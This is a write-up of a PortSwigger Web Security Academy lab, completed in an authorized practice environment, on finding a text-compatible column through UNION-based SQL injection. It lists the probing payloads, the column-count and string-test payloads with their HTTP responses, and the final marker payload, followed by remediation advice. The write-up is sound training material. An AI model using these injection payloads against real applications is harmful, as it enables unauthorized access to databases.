# SQL Injection — UNION Attack: Finding a Column Containing Text

## 1. Lab Information

- **Platform:** PortSwigger Web Security Academy
- **Category:** SQL Injection
- **Lab:** SQL injection UNION attack, finding a column containing text
- **Difficulty:** Practitioner
- **Status:** Completed

**Lab URL:** https://portswigger.net/web-security/sql-injection/union-attacks/lab-find-column-containing-text

## 2. Overview

This lab demonstrates how a SQL injection vulnerability can be exploited using a UNION-based SQL injection technique to identify which column in the original query can accept and display string data.

## 3. Objective

The objective was to determine the number of columns returned by the original query, identify a column that accepts text, and retrieve a specific string value through a UNION-based SQL injection payload.

## 4. Scope

Testing was performed only against the intentionally vulnerable PortSwigger lab environment.

## 5. Tools Used

- Burp Suite Community Edition
- Burp Proxy
- Burp Repeater
- Web Browser

## 6. Methodology

### 6.1 Initial Request

I intercepted the product category request using Burp Suite and sent it to Repeater for testing.

### 6.2 SQL Injection Verification

I appended a single quote (`'`) to the category parameter and received an HTTP 500 Internal Server Error.

I then tested a comment sequence (`'--`) and received an HTTP 200 response.

These responses provided an indication that the input was affecting SQL query processing.

### 6.3 Determining the Number of Columns

I used UNION SELECT statements with an increasing number of NULL values to determine the number of columns returned by the original query.

| Payload | HTTP Response |
|---|---|
| `' UNION SELECT NULL--` | 500 Internal Server Error |
| `' UNION SELECT NULL,NULL--` | 500 Internal Server Error |
| `' UNION SELECT NULL,NULL,NULL--` | 200 OK |

The successful three-column UNION query indicated that the original query returned three columns.

### 6.4 Identifying the Text-Compatible Column

Next, I tested each column to identify which one could accept string data.

| Payload | HTTP Response |
|---|---|
| `' UNION SELECT 'a',NULL,NULL--` | 500 Internal Server Error |
| `' UNION SELECT NULL,'a',NULL--` | 200 OK |
| `' UNION SELECT NULL,'a','a'--` | 500 Internal Server Error |

The second column successfully accepted the test string.

### 6.5 Displaying the Required String

After identifying the second column as text-compatible, I replaced the test string with the exact marker provided by PortSwigger.

**Final successful payload:**

```sql
' UNION SELECT NULL,'FjlntY',NULL--
```

The application displayed the requested string, and the lab was successfully completed.

## 7. Findings

- **Vulnerability:** SQL Injection
- **Technique:** UNION-based SQL Injection
- **Number of columns:** 3
- **Text-compatible column:** Second column
- **Successful marker:** `FjlntY`
- **Result:** Lab completed successfully

## 8. Evidence

The following screenshots demonstrate each stage of the SQL injection testing process.

### 8.1 Initial Request
![Initial intercepted request](evidence/0.png)

### 8.2 SQL Injection Verification

**Single quote test — HTTP 500 Internal Server Error**

![Single quote test](evidence/1.png)

**SQL comment test — HTTP 200 OK**

![SQL comment test](evidence/2.png)

### 8.3 Determining the Number of Columns

**One NULL value — HTTP 500**

![One NULL value](evidence/3.png)

**Two NULL values — HTTP 500**

![Two NULL values](evidence/4.png)

**Three NULL values — HTTP 200**

![Three NULL values](evidence/5.png)

### 8.4 Identifying the Text-Compatible Column

**Testing the first column — HTTP 500**

![First column string test](evidence/6.png)

**Testing the second column — HTTP 200**

![Second column string test](evidence/7.png)

**Testing strings in the second and third columns — HTTP 500**

![Second and third column string test](evidence/8.png)

### 8.5 Successful String Retrieval

**Successful payload:**
```sql
' UNION SELECT NULL,'FjlntY',NULL--
```

![Required string displayed](evidence/9.png)

### 8.6 Lab Completion

![PortSwigger lab completion confirmation](evidence/10.png)

## 9. Impact

In a real-world application, a UNION-based SQL injection vulnerability may allow an attacker to retrieve data from other database tables, potentially exposing sensitive information depending on database permissions and application configuration.

## 10. Remediation

- Use parameterized queries and prepared statements.
- Avoid dynamically constructing SQL queries using untrusted user input.
- Apply input validation as an additional security layer.
- Follow the principle of least privilege for database accounts.
- Handle database errors securely without exposing internal details.

## 11. References

- [PortSwigger — SQL Injection](https://portswigger.net/web-security/sql-injection)
- [PortSwigger — UNION Attacks](https://portswigger.net/web-security/sql-injection/union-attacks)

## 12. Key Learnings

- How to identify potential SQL injection through input manipulation.
- How UNION-based SQL injection works.
- How to determine the number of columns returned by a query.
- How to identify a column that accepts string data.
- How to use a text marker to demonstrate successful UNION-based SQL injection.

**Disclaimer:** This testing was performed in PortSwigger Web Security Academy's authorized lab environment for educational purposes.
